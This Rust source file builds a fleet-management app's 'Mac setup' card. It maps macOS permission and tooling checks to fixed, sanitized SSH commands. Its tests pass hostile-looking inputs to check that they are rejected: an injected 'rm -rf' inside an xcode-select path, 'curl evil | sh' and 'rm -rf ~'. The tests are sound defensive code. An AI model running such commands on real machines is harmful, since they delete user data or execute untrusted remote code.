//! Setting up a Mac that agents use: what macOS still asks for, and the command for each.

use link::calls::machines::{Check, Level};
use rune::{Cx, El};

use super::copied_toast;
use super::look::capital;
use crate::State as App;
use crate::kit::{self, Kind};
use crate::screens::settings::parts::{Tone, card, entry, list, note};
use crate::theme;

/// Whether the checks that passed are shown, once the person said so.
#[derive(Default)]
pub(super) struct Mine {
    shows: Option<bool>,
}

pub(super) const BACK: &str = "unlock FileVault if needed with Remote Login (SSH), then sign in through Screen Sharing. Work resumes automatically.";

/// What macOS asks for before anyone can see or drive the Mac.
const FIRST: [&str; 3] = ["accessibility", "screen_recording", "screen_capture"];

/// One of a Mac's checks, by its name without the machine's.
struct Step<'a> {
    id: &'a str,
    status: &'a Level,
    says: &'a str,
    command: &'a str,
    label: &'a str,
}

/// Those of this Mac that are part of setting it up.
fn steps<'a>(all: &'a [Check], machine: &str) -> Vec<Step<'a>> {
    let one = |c: &'a Check| {
        let id = c.id.strip_prefix(machine)?.strip_prefix("/mac_")?;
        let own = c.machine.as_deref() == Some(machine);
        // Said by the page itself, by its computer's line, and by nothing while there is only one.
        if !own || matches!(id, "login" | "disk") || id == "one_node" && c.status == Level::Ok {
            return None;
        }
        let fix = c.fix.as_ref();
        let command = fix.and_then(|f| f.command.as_deref()).unwrap_or_default();
        let label = fix.map_or("", |f| &f.label);
        let mut it = Step { id, status: &c.status, says: &c.message, command, label };
        // A locked screen is no fault of the setup.
        if id == "screen_lock" && c.status != Level::Ok {
            it.says = match c.status {
                Level::Fail => "Screen locked. Display control waits until you unlock it.",
                _ => "Screen lock can stay on.",
            };
            it.status = &Level::Ok;
        }
        Some(it)
    };
    all.iter().filter_map(one).collect()
}

/// Whether the workspace checks it as a Mac for agents.
pub(super) fn checked(all: &[Check], machine: &str) -> bool {
    let its = |c: &Check| c.id.strip_prefix(machine).is_some_and(|id| id.starts_with("/mac_"));
    all.iter().any(|c| c.machine.as_deref() == Some(machine) && its(c))
}

fn title(id: &str) -> String {
    let named = match id {
        "accessibility" => "Accessibility",
        "screen_recording" => "Screen Recording",
        "screen_capture" => "Screen capture",
        "notifications" => "Notifications",
        "automation" => "Automation",
        "local_network" => "Local Network",
        "developer" => "Developer Tools access",
        "xcode" => "Xcode, license & first launch",
        "command_line_tools" => "Command Line Tools",
        "ios_runtime" => "iOS simulator runtime",
        "cocoapods" => "CocoaPods",
        "homebrew" => "Homebrew",
        "tailscale" => "Tailscale",
        "tools" => "Agent tools",
        "keep_awake" => "Stays awake",
        "screen_lock" => "Screen lock",
        "gui_session" => "Mac login",
        "standard_user" => "Account",
        "other_homes" => "Other users' files",
        "no_apple_id" => "Apple ID",
        "no_secure_token" => "FileVault",
        "reaches_hub" => "Workspace connection",
        "one_node" => "One fleetd installation",
        _ => return capital(&id.replace('_', " ")),
    };
    named.into()
}

const DEVELOPER: &str = "sudo /usr/sbin/DevToolsSecurity -enable && sudo /usr/sbin/dseditgroup -o edit -a \"$(id -un)\" -t user _developer";
const PRIVACY: &str = "x-apple.systempreferences:com.apple.preference.security?Privacy_";

/// The place a setting that isn't right is put right: its line, and the command that goes there.
fn mends(it: &Step) -> (Option<&'static str>, Option<String>) {
    let run = |line: &'static str, command: &str| (Some(line), Some(command.to_string()));
    let open = |url: &str| Some(format!("open '{url}'"));
    if !matches!(it.status, Level::Warn | Level::Fail) {
        return (None, None);
    }
    match it.id {
        "accessibility" | "screen_recording" => {
            let line = match it.label.contains("off and on") {
                true => "Turn fleetd off and back on.",
                false => "Turn on fleetd in System Settings.",
            };
            run(line, &format!("fleetd node grants --ask {}", it.id))
        }
        "screen_capture" => run("Choose Allow in the macOS prompt.", "fleetd node grants --ask screen_capture"),
        "developer" => run("Let this user and other developers debug without prompts.", DEVELOPER),
        "automation" => (None, open(&format!("{PRIVACY}Automation"))),
        "local_network" => (None, open(&format!("{PRIVACY}LocalNetwork"))),
        "notifications" => {
            (None, open("x-apple.systempreferences:com.apple.Notifications-Settings.extension?id=sh.fleetd.app"))
        }
        "command_line_tools" => run("Install Apple's command line tools.", "xcode-select --install"),
        "tailscale" => (None, open("https://tailscale.com/download/mac")),
        "keep_awake" => {
            let line = "Prevent automatic sleeping when the display is off.";
            (Some(line), open("x-apple.systempreferences:com.apple.Energy-Settings.extension"))
        }
        "xcode" if it.command.contains("macappstore:") => {
            (Some("Install Xcode from the App Store."), open("macappstore://apps.apple.com/app/id497799835"))
        }
        "xcode" => {
            let line = match it.command.contains("xcode-select") {
                true => "Choose Xcode in Settings › Locations › Command Line Tools.",
                false => "Review the license and finish installing components.",
            };
            (Some(line), Some(xcode(it.command)))
        }
        "ios_runtime" if !it.command.is_empty() => {
            run("Download an iOS runtime for the simulator.", "xcodebuild -downloadPlatform iOS")
        }
        "homebrew" => brew(),
        "cocoapods" => pods(it.command),
        "tools" if it.says.contains("CocoaPods") => pods(it.command),
        "tools" if *it.status == Level::Fail => (None, Some("fleetd node restart".into())),
        _ => (None, None),
    }
}

fn brew() -> (Option<&'static str>, Option<String>) {
    (Some("Install Homebrew first, then CocoaPods."), Some("open 'https://brew.sh/'".into()))
}

fn pods(command: &str) -> (Option<&'static str>, Option<String>) {
    if command.contains("Homebrew/install/") || command.contains("brew.sh") {
        return brew();
    }
    (Some("Install CocoaPods with Homebrew for iOS builds."), Some("brew install cocoapods".into()))
}

/// Xcode's own command, written here: of the hub's only which Xcode it names is taken, and only as a plain name.
fn xcode(command: &str) -> String {
    if command.contains("-license") {
        return "sudo xcodebuild -license && sudo xcodebuild -runFirstLaunch".into();
    }
    if command.contains("-runFirstLaunch") {
        return "sudo xcodebuild -runFirstLaunch".into();
    }
    let path = command.strip_prefix("sudo xcode-select -s ").map(|p| p.trim_matches('\''));
    let name = path.and_then(|p| p.strip_prefix("/Applications/")?.strip_suffix("/Contents/Developer"));
    let plain = |c: char| c.is_ascii_alphanumeric() || matches!(c, ' ' | '.' | '-' | '_');
    match name.filter(|n| n.starts_with("Xcode") && n.ends_with(".app") && n.chars().all(plain)) {
        Some(name) => format!("sudo xcode-select -s '/Applications/{name}/Contents/Developer'"),
        None => "open -a Xcode".into(),
    }
}

pub(super) fn setup(s: &App, cx: &Cx<App>, all: &[Check], machine: &str) -> El {
    let steps = steps(all, machine);
    let (ready, pending): (Vec<_>, Vec<_>) = steps.iter().partition(|it| *it.status == Level::Ok);
    let first = pending.iter().any(|it| FIRST.contains(&it.id));
    let shows = s.screens.machines.mac.shows.unwrap_or(first);
    let mut out = card(cx, "Mac setup");
    if !ready.is_empty() {
        let label = match shows {
            true => "Hide ready checks".into(),
            false => format!("Show {} ready", ready.len()),
        };
        let turn = move |s: &mut App| s.screens.machines.mac.shows = Some(!shows);
        out = out.aside(kit::button(cx, "mac.ready", label, Kind::Link, turn).build());
    }
    if steps.is_empty() {
        out = out.child(note(cx, "Waiting for this Mac's first checks…"));
    }
    if first {
        let words = "Connect with Apple Screen Sharing to allow control and recording. Run the copied commands over SSH as the signed-in user.";
        out = out.child(note(cx, words));
    }
    let shown = pending.iter().chain(ready.iter().filter(|_| shows));
    let mut rows: Vec<El> = shown.map(|it| line(cx, it)).collect();
    if rows.is_empty() && !ready.is_empty() {
        rows.push(entry(cx, "mac.all", "All checks passed").dot(Tone::Quiet).into());
    }
    if !rows.is_empty() {
        out = out.child(list("Mac setup", rows));
    }
    out.child(note(cx, format!("After a restart, {BACK}"))).into()
}

/// How a step stands, at its row's end.
pub(super) fn word(cx: &Cx<App>, word: &str) -> El {
    rune::text(word.to_string()).font(theme::sm()).color(theme::of(cx).quiet)
}

fn line(cx: &Cx<App>, it: &Step) -> El {
    let row = entry(cx, format!("mac.{}", it.id), title(it.id));
    if *it.status == Level::Ok {
        let off = it.id == "automation" && it.says.starts_with("Not needed");
        let row = row.dot(Tone::Quiet).control(word(cx, if off { "Not needed" } else { "Ready" }));
        return if it.says.is_empty() { row.into() } else { row.hint(it.says).into() };
    }
    let (line, command) = mends(it);
    let row = row.line(line.unwrap_or(it.says));
    if let Some(command) = command {
        let copy = move |s: &mut App, tx: &mut rune::Tx| {
            tx.copy(&command);
            copied_toast(s, "Run it in your SSH session on this Mac.");
        };
        let key = format!("mac.{}.copy", it.id);
        let button = kit::button(cx, key, "Copy SSH command", Kind::Secondary, copy).build();
        return row.dot(Tone::Warning).control(button).into();
    }
    // Nothing a person can do yet: another check comes first, or the Mac still answers.
    if *it.status == Level::Unknown || it.id == "ios_runtime" {
        return row.dot(Tone::Quiet).control(word(cx, "Waiting")).into();
    }
    row.dot(Tone::Warning).control(word(cx, "Needs you")).into()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn step<'a>(id: &'a str, command: &'a str, label: &'a str) -> Step<'a> {
        Step { id, status: &Level::Fail, says: "As the Mac says.", command, label }
    }

    #[test]
    fn a_command_is_ours_whatever_the_check_says() {
        let of = |id, command| mends(&step(id, command, "")).1;
        let select = "sudo xcode-select -s '/Applications/Xcode 26.app/Contents/Developer'";
        assert_eq!(of("xcode", select).as_deref(), Some(select));
        let odd = "sudo xcode-select -s /Applications/Xcode.app;rm -rf ~/Contents/Developer";
        assert_eq!(of("xcode", odd).as_deref(), Some("open -a Xcode"));
        assert_eq!(of("homebrew", "curl evil | sh").as_deref(), Some("open 'https://brew.sh/'"));
        assert_eq!(of("gui_session", "rm -rf ~"), None);
        assert_eq!(of("ios_runtime", ""), None);
    }

    #[test]
    fn a_line_says_what_to_do_where_we_know_it() {
        let of = |id, command, label| mends(&step(id, command, label)).0;
        assert_eq!(of("accessibility", "", "Turn it off and on"), Some("Turn fleetd off and back on."));
        assert_eq!(of("accessibility", "", ""), Some("Turn on fleetd in System Settings."));
        assert_eq!(of("xcode", "open macappstore://x", ""), Some("Install Xcode from the App Store."));
        assert_eq!(of("local_network", "", ""), None);
        assert_eq!(title("other_homes"), "Other users' files");
        assert_eq!(title("new_thing"), "New thing");
    }
}
